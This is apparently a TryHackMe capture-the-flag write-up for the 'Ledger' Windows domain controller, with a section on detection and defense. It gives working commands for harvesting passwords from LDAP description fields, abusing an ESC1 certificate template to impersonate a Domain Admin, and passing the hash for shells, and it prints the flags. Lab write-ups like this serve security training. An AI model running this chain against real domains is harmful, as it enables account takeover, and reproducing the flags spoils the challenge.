---
tags:
  - CTF
  - TryHackMe
  - writeup
  - active-directory
  - adcs
  - bloodhound
  - certipy
  - esc1
  - ldap
  - pass-the-hash
  - windows
  - ad-cs
difficulty: Hard
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{ENUMERATION_IS_THE_KEY}
  user: THM{ENUMERATION_IS_THE_KEY}
  root: THM{THE_BYPASS_IS_CERTIFIED!}
---

# Ledger — TryHackMe

## Summary
A Windows Domain Controller (`labyrinth.thm.local`, domain `thm.local`). Initial access via credentials embedded in LDAP user description fields. Privilege escalation via **ESC1** — a misconfigured AD CS certificate template (`ServerAuth`) that allows any authenticated user to request a certificate impersonating any domain account, including Domain Admins.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `THM{ENUMERATION_IS_THE_KEY}` |
| Root flag | `THM{THE_BYPASS_IS_CERTIFIED!}` |

---

## Enumeration
```bash
echo "<IP> labyrinth.thm.local thm.local" >> /etc/hosts

nmap -sCV -T4 <IP>
# 53 DNS, 88 Kerberos, 135 RPC, 139/445 SMB
# 389/636/3268/3269 LDAP, 3389 RDP, 5985 WinRM
# Domain: thm.local, Hostname: labyrinth.thm.local → DC confirmed
# CA name visible in TLS cert: thm-LABYRINTH-CA → AD CS is running
```

---

## Step 1 — LDAP Enumeration (Credentials in User Descriptions)

With anonymous or low-credential LDAP access, enumerate user `description` attributes — a common misconfiguration where admins store temporary passwords.

```bash
# Anonymous LDAP bind — enumerate user descriptions
ldapsearch -x -H ldap://<IP> \
  -b "DC=thm,DC=local" \
  "(objectClass=user)" \
  sAMAccountName description \
  2>/dev/null | grep -A1 "description:"

# Or with nxc
nxc ldap thm.local -u '' -p '' -M get-desc-users
```

Finds credentials for a domain user (e.g., `SUSANNA_MCKNIGHT`) stored in their description field.

> [!tip] Always Check LDAP Description Fields
> Admins routinely store temporary passwords in user `description` attributes. Also check `info`, `comment`, and `adminDescription`. These are readable by any authenticated user and often by anonymous bind.

---

## Step 2 — BloodHound Enumeration

```bash
bloodhound-python -u 'SUSANNA_MCKNIGHT@thm.local' \
  -p '<password>' --zip \
  -dc labyrinth.thm.local \
  -c All -d thm.local -ns <IP>
```

BloodHound shows:
- No direct escalation path via DACL abuse from SUSANNA_MCKNIGHT
- `BRADLEY_ORTIZ` is a **Domain Admin**
- AD CS is present — pivot to `certipy` for certificate template enumeration

---

## Step 3 — AD CS Enumeration with Certipy

```bash
certipy-ad find \
  -u 'SUSANNA_MCKNIGHT@thm.local' \
  -p '<password>' \
  -dc-ip <IP> \
  -stdout
```

Finds the `ServerAuth` template vulnerable to **ESC1**:

| ESC1 Condition | Status |
|---|---|
| Client Authentication EKU | ✅ Present |
| EnrolleeSuppliesSubject | ✅ Enabled |
| Low-privileged enrollment | ✅ `Authenticated Users` can enroll |
| Manager approval required | ❌ Not required |

All three conditions met = any authenticated user can request a cert impersonating any UPN.

> [!important] ESC1 Three-Condition Check
> ESC1 requires all three: Client Authentication EKU, EnrolleeSuppliesSubject enabled, and low-privileged enrollment rights. If any one is missing, ESC1 does not apply. `certipy find` checks all three automatically.

---

## Step 4 — ESC1 Exploit: Request Certificate as Domain Admin

```bash
# Request certificate impersonating BRADLEY_ORTIZ (Domain Admin)
certipy-ad req \
  -u 'SUSANNA_MCKNIGHT@thm.local' \
  -p '<password>' \
  -ca 'thm-LABYRINTH-CA' \
  -template 'ServerAuth' \
  -upn 'BRADLEY_ORTIZ@thm.local' \
  -dc-ip <IP> \
  -target labyrinth.thm.local
# Outputs: bradley_ortiz.pfx

# NOTE: certipy can be finicky — retry if timeout
```

> [!warning] Certipy Timeouts
> `certipy req` can be finicky with TryHackMe VPN latency. If it times out, retry -- the certificate may have been issued server-side even if the client timed out. Check with `certipy auth` before re-requesting.

---

## Step 5 — Authenticate with Certificate → NT Hash

```bash
certipy-ad auth -pfx bradley_ortiz.pfx -dc-ip <IP>
# Returns NT hash for BRADLEY_ORTIZ
# Hash format: aad3b435b51404eeaad3b435b51404ee:<NT_hash>
# (LM portion is null — only NT hash matters)
```

---

## Step 6 — Pass-the-Hash → Shell → Flags

```bash
# WinRM PTH
evil-winrm -i <IP> -u BRADLEY_ORTIZ -H '<NT_hash>'

# Or psexec for SYSTEM
impacket-psexec thm.local/BRADLEY_ORTIZ@labyrinth.thm.local \
  -hashes aad3b435b51404eeaad3b435b51404ee:<NT_hash>

# User flag (in standard user's Desktop)
type C:\Users\<user>\Desktop\user.txt
# THM{ENUMERATION_IS_THE_KEY}

# Root flag
type C:\Users\Administrator\Desktop\root.txt
# THM{THE_BYPASS_IS_CERTIFIED!}
```

---

## Attack Chain Summary

```
Anonymous LDAP → user description → SUSANNA_MCKNIGHT creds
  → BloodHound: BRADLEY_ORTIZ is DA, no direct DACL path
  → certipy find → ServerAuth template → ESC1 confirmed
  → certipy req -upn BRADLEY_ORTIZ → bradley_ortiz.pfx
  → certipy auth → NT hash for BRADLEY_ORTIZ
  → evil-winrm PTH → DA shell → flags
```

---

## Key Concepts

**ESC1 — EnrolleeSuppliesSubject**
The core misconfiguration: a certificate template has `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` set, meaning the requester can specify any Subject Alternative Name (SAN/UPN) they want. Combined with Client Authentication EKU and open enrollment rights, any domain user can request a certificate saying "I am Administrator" — and the CA will sign it.

The three conditions required for ESC1:
1. Template has Client Authentication EKU (cert can be used for Kerberos/NTLM auth)
2. `EnrolleeSuppliesSubject` is enabled (attacker controls the UPN in the cert)
3. Low-privileged principal has enrollment rights (any authenticated user can request)

**certipy-ad auth → NT hash**
After getting a certificate for a privileged user, `certipy auth` uses PKINIT (Kerberos with a certificate) to authenticate and retrieve the user's NT hash. That hash is then usable for Pass-the-Hash — no password cracking required.

**Credentials in LDAP description fields**
Administrators routinely store temporary/initial passwords in user `description` attributes because it's convenient. These are readable by any authenticated user and often by anonymous LDAP bind. Always check `description`, `info`, `comment`, and `adminDescription` attributes during LDAP enumeration.

**AD CS is Tier 0 infrastructure**
The CA is as sensitive as the DC. ESC1 doesn't require touching the DC directly — it abuses the CA to produce a legitimate certificate that impersonates any domain account. Most orgs treat AD CS as a background service rather than a critical security boundary.

---

## Tools

| Tool | Purpose |
|---|---|
| `ldapsearch` / `nxc` | LDAP enumeration, user description harvest |
| `bloodhound-python` | AD ACL and path enumeration |
| `certipy-ad find` | Enumerate AD CS templates for ESC misconfigs |
| `certipy-ad req` | Request certificate with arbitrary UPN (ESC1) |
| `certipy-ad auth` | Authenticate via certificate → retrieve NT hash |
| `evil-winrm` | WinRM shell via PTH |
| `impacket-psexec` | SYSTEM shell via PTH |

---

## Detection / Defense

| Control | What it Prevents |
|---|---|
| Audit templates with `EnrolleeSuppliesSubject` | Identifies ESC1-vulnerable templates |
| Remove Client Auth EKU from non-auth templates | Limits certificate usability for auth |
| Restrict enrollment to specific groups | Reduces blast radius |
| Monitor Event ID 4886 (Certificate Requested) | Detects unusual certificate requests |
| Never store credentials in LDAP description fields | Removes initial access vector entirely |

---

## Lessons Learned

1. **LDAP description fields are a goldmine.** Temporary passwords stored in user descriptions are a near-universal finding on internal assessments. Always enumerate them — it only takes one command.

2. **AD CS is frequently misconfigured and rarely audited.** ESC1 requires three conditions that are individually reasonable but lethal in combination. Most orgs enable these settings during initial deployment and never revisit them. `certipy find` should be in every AD engagement checklist.

3. **A certificate beats a password.** Certipy produces a `.pfx` that yields an NT hash via PKINIT. No password cracking, no brute-force, no noise in auth logs beyond a certificate request event. The artifact is a legitimate CA-signed certificate.

4. **BloodHound doesn't show AD CS paths by default.** Standard BloodHound collection won't surface ESC1. You need to run `certipy find` separately. The absence of a BloodHound escalation path doesn't mean no path exists.

> [!note] No BloodHound Path Does Not Mean No Path
> Standard BloodHound collection misses AD CS entirely. When BloodHound shows no escalation, always run `certipy find` as a separate check. AD CS misconfigs are one of the most common blind spots.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `evil-winrm` | WinRM shell |
| `BloodHound` | Active Directory attack path mapping |
| `Impacket` | AD / SMB exploitation |
| `Certipy` | AD Certificate Services exploitation |

---

*TryHackMe — Ledger | Pwned*
